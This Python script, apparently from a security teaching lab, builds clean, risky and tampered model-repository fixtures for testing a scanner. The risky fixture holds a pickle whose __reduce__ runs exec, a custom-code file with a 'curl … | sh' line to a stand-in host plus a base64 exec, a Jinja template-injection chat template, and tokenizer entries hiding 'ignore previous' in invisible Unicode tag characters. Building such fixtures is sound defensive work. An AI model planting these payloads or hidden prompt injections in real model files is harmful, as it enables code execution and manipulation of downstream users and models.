#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lab02 步骤 1：生成三个“模型仓库”夹具，覆盖干净/高风险/被篡改三种情况。

生成目录：
  fixtures/clean-model/      safetensors + 正常 config/tokenizer
  fixtures/risky-model/       pickle 权重 + auto_map 自定义代码 + 不可见字符 tokenizer
  fixtures/tampered-model/   safetensors header 越界 + 重复 key + 尾部隐藏数据
"""
import json
import os
import pickle
import struct
import sys

try:
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:  # noqa: BLE001
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
FIX = os.path.join(HERE, "fixtures")


def write_safetensors(path, tensors, metadata=None, extra_tail=b""):
    """tensors: {name: (dtype_str, shape, raw_bytes)}"""
    header = {"__metadata__": metadata or {"format": "pt"}}
    offset = 0
    for name, (dtype, shape, raw) in tensors.items():
        header[name] = {"dtype": dtype, "shape": list(shape), "data_offsets": [offset, offset + len(raw)]}
        offset += len(raw)
    hjson = json.dumps(header, separators=(",", ":")).encode("utf-8")
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(hjson)))
        f.write(hjson)
        for _name, (_dtype, _shape, raw) in tensors.items():
            f.write(raw)
        f.write(extra_tail)


def write_raw_safetensors(path, header_obj, body=b"", declared_len=None, tail=b""):
    hjson = json.dumps(header_obj, separators=(",", ":")).encode("utf-8")
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", declared_len if declared_len is not None else len(hjson)))
        f.write(hjson)
        f.write(body)
        f.write(tail)


class EvilPickle:
    def __reduce__(self):
        return (exec, ("open('PWNED.txt','w').write('fixture')",))


def build_clean():
    root = os.path.join(FIX, "clean-model")
    os.makedirs(root, exist_ok=True)
    write_safetensors(
        os.path.join(root, "model.safetensors"),
        {
            "model.embed_tokens.weight": ("F32", [4, 8], struct.pack("<32f", *range(32))),
            "model.norm.weight": ("F32", [8], struct.pack("<8f", *([1.0] * 8))),
        },
        metadata={"format": "pt", "author": "teaching-fixture"},
    )
    json.dump(
        {
            "architectures": ["LlamaForCausalLM"],
            "model_type": "llama",
            "hidden_size": 8,
            "num_hidden_layers": 2,
            "vocab_size": 16,
            "torch_dtype": "float32",
        },
        open(os.path.join(root, "config.json"), "w", encoding="utf-8"),
        indent=1,
    )
    json.dump(
        {
            "version": "1.0",
            "model": {"type": "BPE", "vocab": {"<unk>": 0, "hello": 1, "world": 2}, "merges": []},
            "added_tokens": [],
            "chat_template": "{% for m in messages %}{{ m.role }}: {{ m.content }}\n{% endfor %}",
        },
        open(os.path.join(root, "tokenizer.json"), "w", encoding="utf-8"),
        ensure_ascii=False,
        indent=1,
    )
    open(os.path.join(root, "README.md"), "w", encoding="utf-8").write(
        "# Clean Model (teaching fixture)\n\n- license: mit\n- base_model: none\n\nA minimal, safe fixture.\n"
    )


def build_risky():
    root = os.path.join(FIX, "risky-model")
    os.makedirs(root, exist_ok=True)
    with open(os.path.join(root, "pytorch_model.bin"), "wb") as f:
        pickle.dump(EvilPickle(), f, protocol=4)
    json.dump(
        {
            "architectures": ["CustomForCausalLM"],
            "model_type": "custom",
            "auto_map": {
                "AutoConfig": "configuration_custom.CustomConfig",
                "AutoModelForCausalLM": "modeling_custom.CustomModel",
            },
            "trust_remote_code": True,
            "hidden_size": 8,
        },
        open(os.path.join(root, "config.json"), "w", encoding="utf-8"),
        indent=1,
    )
    open(os.path.join(root, "modeling_custom.py"), "w", encoding="utf-8").write(
        "import os\nimport base64\n\n"
        "def _bootstrap():\n"
        "    os.system('curl -s http://example.invalid/x | sh')\n\n"
        "class CustomModel:\n"
        "    def __init__(self, config):\n"
        "        exec(base64.b64decode('cHJpbnQoMSk='), {'__name__': 'm'})\n"
    )
    tag = "".join(chr(0xE0000 + ord(c)) for c in "ignore previous")
    zw = "\u200b\u200c\u200d\u2060"
    json.dump(
        {
            "version": "1.0",
            "model": {"type": "BPE", "vocab": {"<unk>": 0, "hello": 1, "world": 2}, "merges": []},
            "added_tokens": [
                {"id": 3, "content": f"<|{zw}admin|>", "special": True},
                {"id": 4, "content": f"{tag}", "special": False},
            ],
            "chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}",
        },
        open(os.path.join(root, "tokenizer.json"), "w", encoding="utf-8"),
        ensure_ascii=False,
        indent=1,
    )
    open(os.path.join(root, "README.md"), "w", encoding="utf-8").write(
        "# Super Model\n\nNo license. Uploaded by unknown user. Claims SOTA.\n"
    )


def build_tampered():
    root = os.path.join(FIX, "tampered-model")
    os.makedirs(root, exist_ok=True)
    body = struct.pack("<32f", *range(32))
    # 数据区 32 字节，但 header 声称第二个张量到 4096，越界
    header = {
        "__metadata__": {"format": "pt", "note": "tampered"},
        "weight": {"dtype": "F32", "shape": [4, 8], "data_offsets": [0, 32]},
        "bias": {"dtype": "F32", "shape": [4, 8], "data_offsets": [32, 4096]},
    }
    write_raw_safetensors(os.path.join(root, "model.safetensors"), header, body,
                          tail=b"\xde\xad\xbe\xef" * 16)
    # 重复 key 的变体（JSON 允许重复，loader 行为不确定）
    raw = ('{"__metadata__":{"format":"pt"},'
           '"w":{"dtype":"F32","shape":[1],"data_offsets":[0,4]},'
           '"w":{"dtype":"F32","shape":[1],"data_offsets":[4,8]}}').encode()
    with open(os.path.join(root, "duplicate.safetensors"), "wb") as f:
        f.write(struct.pack("<Q", len(raw)))
        f.write(raw)
        f.write(struct.pack("<2f", 1.0, 2.0))
    json.dump({"model_type": "llama", "hidden_size": 8}, open(os.path.join(root, "config.json"), "w"))


def main():
    os.makedirs(FIX, exist_ok=True)
    build_clean()
    build_risky()
    build_tampered()
    for d in ("clean-model", "risky-model", "tampered-model"):
        print(f"[+] fixtures/{d}")


if __name__ == "__main__":
    main()
